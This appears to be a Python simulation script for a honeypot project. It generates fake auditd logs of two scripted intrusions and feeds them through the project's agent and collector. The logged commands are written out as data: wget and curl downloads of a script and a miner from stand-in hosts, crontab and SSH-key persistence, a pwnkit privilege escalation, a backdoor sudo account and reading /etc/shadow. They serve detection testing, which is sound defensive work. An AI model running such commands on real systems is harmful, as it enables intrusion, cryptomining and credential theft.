"""Simulation de bout en bout d'une VM leurre, sans VM.

Génère un audit.log réaliste (deux attaques), puis fait tourner le VRAI agent contre le VRAI collecteur
(HTTP local). Les données vont dans ./data-vms, la source « VMs » du dashboard.

    python scripts/simulate_vm.py
"""
import os
import subprocess
import sys
import tempfile
import threading
import time
from datetime import datetime, timedelta, timezone
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))

from aiohttp import web  # noqa: E402

from collector.__main__ import make_app  # noqa: E402
from collector.ingest import VMStore  # noqa: E402

SENSOR = "vm-linux-sim"
DATA = Path(os.getenv("HP_VM_DATA_DIR", ROOT / "data-vms")).resolve()


class Audit:
    """Écrit des enregistrements au format auditd brut."""

    def __init__(self, start):
        self.t = start
        self.serial = 9000
        self.lines = []
        self.pid = 4000

    def _head(self, rtype):
        return f"type={rtype} msg=audit({self.t.timestamp():.3f}:{self.serial}):"

    def _next(self, seconds):
        self.t += timedelta(seconds=seconds)
        self.serial += 1

    def _arg(self, i, a):
        if any(c in a for c in ' "\'\\$*|;&<>') or not a.isprintable():
            return f"a{i}={a.encode().hex().upper()}"
        return f'a{i}="{a}"'

    def login(self, user, ip, ok, ses, gap=2.0):
        self._next(gap)
        if ok:
            self.lines.append(f"{self._head('USER_LOGIN')} pid=812 uid=0 auid=0 ses={ses} msg='op=login acct=\"{user}\" "
                              f"exe=\"/usr/sbin/sshd\" hostname={ip} addr={ip} terminal=sshd res=success'")
        else:
            self.lines.append(f"{self._head('USER_AUTH')} pid=812 uid=0 auid=4294967295 ses=4294967295 msg='op=PAM:authentication "
                              f"grantors=? acct=\"{user}\" exe=\"/usr/sbin/sshd\" hostname={ip} addr={ip} terminal=ssh res=failed'")

    def exec(self, argv, ses, uid=0, auid=0, cwd="/root", ppid=None, exe=None, gap=4.0):
        self._next(gap)
        self.pid += 7
        exe = exe or (f"/usr/bin/{argv[0]}" if "/" not in argv[0] else argv[0])
        h = lambda t: self._head(t)  # noqa: E731
        ppid = ppid or 3000 + int(ses)  # par défaut : enfant du shell interactif de la session
        self.lines += [
            f"{h('SYSCALL')} arch=c000003e syscall=59 success=yes exit=0 items=2 ppid={ppid} pid={self.pid} "
            f"auid={auid} uid={uid} gid={uid} euid={uid} tty=pts0 ses={ses} comm=\"{argv[0][-15:]}\" exe=\"{exe}\" key=\"hp_exec\"",
            f"{h('EXECVE')} argc={len(argv)} " + " ".join(self._arg(i, a) for i, a in enumerate(argv)),
            f'{h("CWD")} cwd="{cwd}"',
            f'{h("PATH")} item=0 name="{exe}" inode=1234 nametype=NORMAL',
            f"{h('EOE')}",
        ]
        return self.pid

    def connect(self, ip, port, ses, exe, pid=None, gap=0.5):
        self._next(gap)
        saddr = "0200" + port.to_bytes(2, "big").hex() + bytes(int(x) for x in ip.split(".")).hex() + "0" * 16
        self.lines += [
            f"{self._head('SYSCALL')} arch=c000003e syscall=42 success=yes exit=0 pid={pid or self.pid} auid=0 uid=0 ses={ses} "
            f"exe=\"{exe}\" key=\"hp_net\"",
            f"{self._head('SOCKADDR')} saddr={saddr.upper()}",
            f"{self._head('EOE')}",
        ]

    def write(self, path, ses, exe, cwd="/root", create=True, pid=None, key="hp_file", gap=0.3):
        self._next(gap)
        parent = path.rsplit("/", 1)[0] or "/"
        self.lines += [
            f"{self._head('SYSCALL')} arch=c000003e syscall=257 success=yes exit=3 pid={pid or self.pid} auid=0 uid=0 ses={ses} "
            f"exe=\"{exe}\" key=\"{key}\"",
            f'{self._head("CWD")} cwd="{cwd}"',
            f'{self._head("PATH")} item=0 name="{parent}/" inode=10 nametype=PARENT',
            f'{self._head("PATH")} item=1 name="{path}" inode=11 nametype={"CREATE" if create else "NORMAL"}',
            f"{self._head('EOE')}",
        ]


def scenario() -> str:
    now = datetime.now(timezone.utc)
    a = Audit(now - timedelta(hours=3))
    # --- attaque 1 : brute-force puis mineur + persistance par clé SSH
    for pwd_try in range(3):
        a.login("root", "203.0.113.50", False, None)
    a.login("root", "203.0.113.50", True, 12)
    a.exec(["uname", "-a"], 12)
    a.exec(["cat", "/proc/cpuinfo"], 12)
    a.exec(["nproc"], 12, gap=2)
    a.exec(["wget", "-q", "http://198.51.100.77/k.sh", "-O", "/tmp/k.sh"], 12, cwd="/tmp")
    a.connect("198.51.100.77", 80, 12, "/usr/bin/wget")
    a.write("/tmp/k.sh", 12, "/usr/bin/wget", key="hp_drop")
    a.exec(["chmod", "+x", "/tmp/k.sh"], 12, cwd="/tmp")
    sh = a.exec(["/bin/sh", "/tmp/k.sh"], 12, cwd="/tmp", exe="/usr/bin/dash")
    a.exec(["curl", "-s", "-o", "/dev/shm/.x", "http://198.51.100.77/xmrig"], 12, ppid=sh, gap=1)
    a.connect("198.51.100.77", 80, 12, "/usr/bin/curl")
    a.write("/dev/shm/.x", 12, "/usr/bin/curl", key="hp_drop")
    a.exec(["/dev/shm/.x", "-o", "stratum+tcp://pool.example.net:4444", "--donate-level", "1", "-B"], 12, ppid=sh, gap=1)
    a.connect("192.0.2.90", 4444, 12, "/dev/shm/.x")
    a.exec(["crontab", "-"], 12, ppid=sh)
    a.write("/var/spool/cron/crontabs/root", 12, "/usr/bin/crontab")
    a.exec(["sh", "-c", "echo 'ssh-rsa AAAAB3NzaC1yc2E sim-attacker' >> /root/.ssh/authorized_keys"], 12, ppid=sh, exe="/usr/bin/dash")
    a.write("/root/.ssh/authorized_keys", 12, "/usr/bin/dash", create=False)
    a.exec(["rm", "-f", "/root/.bash_history", "/tmp/k.sh"], 12)

    # --- attaque 2 : compte non privilégié, élévation de privilèges, création d'un compte
    a.t = now - timedelta(hours=1)
    a.login("ubuntu", "198.51.100.140", True, 13)
    a.exec(["id"], 13, uid=1000, auid=1000, cwd="/home/ubuntu", gap=8)
    a.exec(["find", "/", "-perm", "-4000", "-type", "f"], 13, uid=1000, auid=1000, cwd="/home/ubuntu", gap=25)
    a.exec(["curl", "-sLO", "https://203.0.113.200/cve-2021-4034.tgz"], 13, uid=1000, auid=1000, cwd="/home/ubuntu", gap=40)
    a.connect("203.0.113.200", 443, 13, "/usr/bin/curl")
    a.exec(["tar", "xzf", "cve-2021-4034.tgz"], 13, uid=1000, auid=1000, cwd="/home/ubuntu", gap=12)
    pwn = a.exec(["./pwnkit"], 13, uid=1000, auid=1000, cwd="/home/ubuntu", exe="/home/ubuntu/pwnkit", gap=6)
    root_sh = a.exec(["/bin/sh"], 13, uid=0, auid=1000, cwd="/home/ubuntu", exe="/usr/bin/dash", ppid=pwn, gap=1)
    a.exec(["useradd", "-m", "-s", "/bin/bash", "-G", "sudo", "sysupdate"], 13, uid=0, auid=1000, ppid=root_sh, gap=30)
    a.write("/etc/passwd", 13, "/usr/sbin/useradd", create=False)
    a.write("/etc/shadow", 13, "/usr/sbin/useradd", create=False)
    a.exec(["cat", "/etc/shadow"], 13, uid=0, auid=1000, ppid=root_sh, gap=15)
    return "\n".join(a.lines) + "\n"


def purge(store):
    """Relancer la simulation remplace ses propres données, sans toucher aux autres capteurs."""
    svc = f"vm:{SENSOR}"
    c = store.db
    sids = [r[0] for r in c.execute("SELECT id FROM sessions WHERE service=?", (svc,))]
    for table in ("commands", "auth", "techniques"):
        c.execute(f"DELETE FROM {table} WHERE service=?", (svc,))
    c.executemany("DELETE FROM sessions WHERE id=?", [(s,) for s in sids])
    c.execute("DELETE FROM vm_events WHERE sensor=?", (SENSOR,))
    c.execute("DELETE FROM vm_sessions WHERE sensor=?", (SENSOR,))


def main():
    store = VMStore(DATA)
    purge(store)
    token = store.add_sensor(SENSOR, "linux")
    app = make_app(store)
    runner = web.AppRunner(app)
    port = 18943
    ready = threading.Event()

    def serve():
        import asyncio
        loop = asyncio.new_event_loop()
        asyncio.set_event_loop(loop)
        loop.run_until_complete(runner.setup())
        loop.run_until_complete(web.TCPSite(runner, "127.0.0.1", port).start())
        ready.set()
        loop.run_forever()

    threading.Thread(target=serve, daemon=True).start()
    ready.wait(10)

    with tempfile.TemporaryDirectory() as tmp:
        log = Path(tmp) / "audit.log"
        log.write_text(scenario(), encoding="utf-8")
        tok = Path(tmp) / "token"
        tok.write_text(token, encoding="utf-8")
        r = subprocess.run([sys.executable, str(ROOT / "agent" / "hp_agent.py"), "--collector", f"http://127.0.0.1:{port}",
                            "--sensor", SENSOR, "--token-file", str(tok), "--audit-log", str(log), "--once"],
                           capture_output=True, text=True, timeout=60)
        if r.returncode != 0:
            print(r.stdout, r.stderr)
            raise SystemExit("l'agent a échoué")
    time.sleep(0.5)
    for name, os_name, created, last, ip, n in store.sensors():
        print(f"capteur {name} ({os_name}) : {n} événements reçus, dernier contact {last}")
    c = store.db
    print("sessions :", c.execute("SELECT COUNT(*) FROM sessions").fetchone()[0],
          "| commandes :", c.execute("SELECT COUNT(*) FROM commands").fetchone()[0],
          "| événements bruts :", c.execute("SELECT COUNT(*) FROM vm_events").fetchone()[0],
          "| techniques :", ", ".join(r[0] for r in c.execute("SELECT DISTINCT technique_id FROM techniques ORDER BY 1")))


if __name__ == "__main__":
    main()
